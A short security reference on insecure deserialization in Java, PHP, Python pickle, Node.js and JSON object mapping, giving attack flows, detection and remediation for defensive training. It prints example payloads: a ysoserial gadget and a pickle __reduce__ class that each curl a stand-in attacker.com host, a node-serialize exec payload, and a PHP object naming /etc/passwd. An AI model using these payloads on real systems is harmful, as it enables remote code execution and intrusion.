# Deserialization Reports Reports

## File: README.md

```
# Deserialization Vulnerabilities

This repository contains documentation about insecure deserialization across multiple languages (Java, PHP, Python, Node.js, JSON, and general insecure object mapping).  
Use this repository for defensive research, training, and incident response.

## Structure
- `README.md` — repository overview and quick links.
- `docs/deserialization.md` — detailed write-up (attack flows, examples, detection, remediation).

```

## File: docs/deserialization.md

```
# Deserialization Vulnerabilities

## Overview
Deserialization vulnerabilities occur when untrusted or attacker-controlled data is deserialized into objects.  
If the underlying language or framework supports:

- Magic methods / gadget chains
- Arbitrary code execution during object creation
- Automatic attribute population
- Dangerous built-in deserialization functions

…then attackers can achieve Remote Code Execution (RCE), data manipulation, authentication bypass, or denial of service.

Affected languages: Java, PHP, Python, Node.js, .NET, Ruby, Go, etc.

---

# Java Deserialization RCE

## Overview
Java deserialization becomes dangerous when libraries such as Apache Commons Collections, Spring, Groovy, or JBoss provide gadget chains that can lead to RCE.

## Attack Flow
1. Identify APIs accepting serialized Java objects.
2. Check whether the server deserializes data without validation.
3. Craft serialized payload (e.g., via ysoserial).
4. Send malicious payload → triggers RCE.

## Example (ysoserial)
```
java -jar ysoserial.jar CommonsCollections6 "curl http://attacker.com/pwn" > payload.bin
```

## Detection
- Logs referencing readObject()
- Stack traces showing gadget classes
- Unexpected outbound requests

## Remediation
- Disable Java native serialization
- Use ObjectInputFilter or safe serializers
- Enforce strict allowlists

---

# PHP unserialize() Attack

## Overview
PHP’s unserialize() function can instantiate objects that invoke magic methods like __destruct or __wakeup.

## Attack Flow
1. Locate code paths invoking unserialize() on user input.
2. Create malicious object that abuses gadget methods.
3. Submit serialized object.

## Example Payload
```php
O:4:"Test":1:{s:4:"file";s:12:"/etc/passwd";}
```

## Remediation
- Replace unserialize() with json_decode()
- Use allowed_classes = false

---

# Python Pickle Deserialization

## Overview
Python’s pickle module can execute arbitrary code during deserialization.

## Attack Flow
1. Identify endpoints accepting pickle data.
2. Craft payload with custom __reduce__ method.

## Example Payload
```python
import pickle, os
class RCE:
    def __reduce__(self):
        return (os.system, ("curl http://attacker.com",))
print(pickle.dumps(RCE()))
```

## Remediation
- Never unpickle untrusted input
- Use JSON or safe YAML loaders

---

# Node.js Serialization Attacks

## Overview
Some Node.js libraries (e.g., node-serialize) allow execution of embedded functions.

## Example Payload
```json
{"rce": "_$$ND_FUNC$$_function(){ require('child_process').exec('id'); }()"}
```

## Remediation
- Avoid node-serialize
- Validate JSON schemas strictly

---

# JSON Deserialization Issues

## Overview
Automatic JSON-to-object mapping can lead to mass assignment, privilege escalation, or unsafe property population.

## Example
```json
{
  "username": "user",
  "role": "admin",
  "isSuperUser": true
}
```

## Remediation
- Implement allowlists
- Disable polymorphic deserialization in frameworks

---

# Insecure Object Mapping

## Overview
Frameworks that bind incoming JSON/XML directly into backend objects may expose internal fields.

## Example
```json
{
  "email": "new@gmail.com",
  "isAdmin": "true",
  "credits": 999999
}
```

## Remediation
- Strict model binding policies
- Disable automatic binding for sensitive fields
- Validate input with schemas

---

# Detection & Monitoring
- Monitor for calls to deserialization functions on untrusted input (e.g., unserialize(), pickle.load(), Java ObjectInputStream).
- Alert on anomalous outbound connections triggered shortly after deserialization events.
- Use application logs to detect unexpected class loading or stack traces referencing gadget classes.

---

# Incident Response Notes
- If deserialization RCE is suspected, isolate the service, capture memory/process dumps, and audit recent deployments and logs.
- Rotate credentials, keys, and inspect for persistence/backdoors.
- Patch or remove vulnerable deserialization code paths.

---

```

